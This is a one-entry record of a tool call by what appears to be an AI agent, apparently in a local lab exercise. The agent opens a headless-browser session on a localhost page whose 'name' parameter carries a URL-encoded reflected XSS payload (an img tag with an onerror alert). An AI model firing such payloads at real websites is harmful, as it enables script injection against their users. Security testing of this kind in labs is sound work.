# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, page should load with reflected XSS payload in DOM","directly_call_identifier":"open_payload_url","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":15,"url":"http://127.0.0.1:32851/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%3E"}}
```

